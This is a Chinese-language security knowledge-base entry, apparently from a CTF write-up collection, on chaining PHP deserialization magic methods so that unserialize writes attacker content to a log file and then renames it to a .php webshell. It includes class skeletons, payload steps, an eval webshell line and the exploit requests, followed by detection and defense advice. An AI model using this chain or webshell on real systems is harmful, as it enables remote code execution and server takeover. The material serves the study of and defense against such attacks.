---
id: web-php-deserialization-magic-chain-strsplit-debuginfo-call-file-write
title: PHP 反序列化魔术方法接力：str_split 触发 __toString、var_dump 触发 __debugInfo、未定义属性/方法触发 __get/__call，链尾 file_put_contents 写马再 rename
type: scenario
domain: web
path: web/php/deserialization
technique: php-wakeup-strsplit-debuginfo-call-file-write-chain
tags:
- php
- deserialization
- pop-chain
- magic-method
- debuginfo
- tostring
- call
- file-write
- rename
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:26:36+08:00'
  notes: 已通读原文并逐张核对22图；wakeup到tostring到get到debuginfo到call到Mamba写文件与Out改名两链与原文源码一致；已修正改名链为I.name直接指向Out并将str_replace替换串还原为第五人格
url: /docs/web/php/deserialization/web-php-deserialization-magic-chain-strsplit-debuginfo-call-file-write/
draft: false
kb_aliases:
- PHP POP 链写马
- __debugInfo 写文件
- __call rename 改后缀
- str_split 触发 __toString
- 魔术方法接力 file_put_contents
---

## 一句话结论

当 `unserialize($_POST["data"])` 前的类集合里同时存在 `__wakeup`、`__toString`、`__get`、`__debugInfo`、`__call` 时，可以把对象属性按“下一条魔术方法的触发者”逐层指好，构造出 `__wakeup → __toString → __get → __debugInfo → __call → file_put_contents` 的自动接力链：反序列化即把 `$_POST["content"]` 写成 `time().log` 文件，再换用 chain 尾为 `rename` 的版本把日志改名为 `.php` 后缀的 webshell。

## 原理

- 每个魔术方法都是一次“类型/操作诱导的自动调用”，攻击者只需控制属性指向：
  - `Man::__wakeup()` 执行 `str_split($this->name)`：`str_split` 需要字符串，传入对象触发 `What::__toString()`；
  - `What::__toString()` 执行 `echo $this->Kun->hobby`：访问 `Can` 对象不存在的属性 `hobby`，触发 `Can::__get('hobby')`；
  - `Can::__get()` 执行 `var_dump($this->Hobby)`：`var_dump` 对对象调用 `__debugInfo()`，进入 `I::__debugInfo()`；
  - `I::__debugInfo()` 执行 `$this->name->say()`：`Say` 对象没有 `say` 方法，触发 `Say::__call('say', ...)`；
  - `Say::__call()` 执行 `$this->evil->Evil()`：evil 为 `Mamba` 时，其 `Evil()` 方法执行 `file_put_contents(time().".log", $_POST["content"])` 并回显文件名；改名链则把 `I.name` 直接指向 `Out`（等价地也可令 `Say.evil=Out`，经未定义方法 `Evil` 再触发 `Out::__call`），由 `Out::__call` 执行 `rename("./".str_replace("..","第五人格",$_POST["o"]), $_POST["n"])`。
- 第一条链负责落地任意内容到可预测的 `time().log` 文件（声明里回显的文件名让攻击者知道实际路径）；第二条链复用同一条魔术方法接力，把链尾换成 `Out::__call` 的 `rename`，把 log 改名为 `.php`，即得到可执行的 webshell。
- `rename` 里的 `str_replace("..", ...)` 只是阻止目录穿越，不影响同目录改名；`./` 前缀把源路径固定在当前工作目录。
- 本质：魔术方法本身都是“正常功能”，但任意对象图 + 自动调用顺序把多个无害方法串成了任意文件写入/改名；`__debugInfo` 与 `__call` 常被审计者忽略，是链中理想的跳板。

## 触发条件

- 存在 `unserialize`/`phar` 等可控反序列化入口（本例 `unserialize($_POST["data"])`）。
- 可用类集合中存在 `__wakeup` 或其它自动入口，并且链上各魔术方法用“对象属性”做下一条跳转（`str_split`/`var_dump`/未定义属性/未定义方法）。
- 链尾 sink 的输入（`$_POST` 内容/路径/新文件名）攻击者可控，且进程对目标目录可写。
- PHP 版本对魔术方法行为与题一致（PHP 7/8 均成立，私有属性序列化需正确转义）。

## 利用步骤

1. 收集源码中所有类的魔术方法，画“触发条件 → 调用”的边：`__wakeup`（反序列化自动）、`__toString`（字符串化）、`__get`（读未定义属性）、`__debugInfo`（var_dump/print_r）、`__call`（调未定义方法）。
2. 按边把对象图串起来：`Man.name → What`，`What.Kun → Can`，`Can.Hobby → I`，`I.name → Say`，`Say.evil → Mamba`（写文件）；改名链把 `I.name` 直接换成 `Out`（`I::__debugInfo` 调 `$this->name->say()`，Out 无 say 方法，触发 `Out::__call` 的 rename）。
3. 生成 payload：用脚本 new 好对象后 `serialize()`；私有属性会带 `\x00类名\x00属性名` 空字节，提交前 `urlencode`（表单）或 base64。
4. 先发 chain 1 写文件：POST `data=<payload1>&content=<?=eval($_POST['cmd']);?>`，记录响应回显的 `时间戳.log`。
5. 再发 chain 2 改名：`data=<payload2>&o=<时间戳>.log&n=shell.php`。
6. 访问 `shell.php`，`cmd` 参数执行命令读 flag。

## PoC

```php
// 链结构示意（真实类名/属性按题目源码）
class Man  { private $name; }   // __wakeup: str_split($this->name)  → __toString
class What { private $Kun; }    // __toString: echo $this->Kun->hobby → __get
class Can  { private $Hobby; }  // __get: var_dump($this->Hobby)     → __debugInfo
class I    { private $name; }   // __debugInfo: $this->name->say()   → __call
class Say  { private $evil; }   // __call: $this->evil->Evil()
class Mamba { }                 // Evil(): file_put_contents(time().".log", $_POST["content"])
class Out  { }                  // __call: rename("./".str_replace("..","第五人格",$_POST["o"]), $_POST["n"])
```

```python
# 生成 payload 的骨架（PHP 端可用等价脚本）
# $m = new Man(); $m->name = $what; $what->Kun = $can; $can->Hobby = $i;
# $i->name = $say; $say->evil = $mamba; echo urlencode(serialize($m));
```

```text
# 两步利用
POST data=<chain1>&content=<?=eval($_POST['cmd']);?>
# 回显 1730000000.log
POST data=<chain2>&o=1730000000.log&n=shell.php
GET /shell.php?cmd=cat%20/flag
```

## 变体与关联

- 触发变体：`str_split` 可换其它需要字符串的内置函数（`trim`、`strlen`、字符串拼接）；`var_dump`/`print_r` 均触发 `__debugInfo`；未定义属性/方法分别触发 `__get`/`__call`，`__set`/`__invoke`/`__isset` 也是常见跳板。
- 链尾变体：`file_put_contents` 写马、`rename`/`copy` 改后缀、`include` 读文件、`system`/`eval` 直接执行。
- 关联：[[web-php-deserialization-wakeup-vardump-debuginfo-tostring-env]]（同以 `__debugInfo` 为跳板，链尾读环境变量）、[[web-php-deserialization-destruct-tostring-set-get-invoke-call-user-func]]（魔术方法组合到 `call_user_func`）、[[web-php-deserialization-call-tostring-set-get-variable-variable-file-read]]（call/tostring/get 组合文件读取）。
- 边界：若入口用 `unserialize($x, ["allowed_classes" => [...]])` 限制了类集合，需要链上类全部白名单内；若魔术方法用 `is_string`/类型检查提前拦截对象，链会断开；PHP 8 对 `__wakeup` 签名/访问级别更严格，需按版本调整。

## 检测与防御

- 检测：审计源码中“魔术方法内调用可被对象化的参数”的组合（`str_split($this->x)`、`var_dump($this->x)`、`$this->x->y`）；对反序列化请求中出现多个类名嵌套、私有属性空字节、chain 型对象图告警；监控 web 目录出现 `*.log` 文件被 rename 成 `.php`。
- 修复：不要对不可信输入 `unserialize`；必须使用时用 `allowed_classes` 收敛到不可被魔术方法串联的类，或改用 JSON；禁止魔术方法内做文件写入/改名/命令执行等危险操作。
- 加固：web 目录不可写或禁止脚本执行（`php_admin_flag engine off`、只读挂载）；上传/日志目录与可执行目录分离；反序列化进程低权限运行。
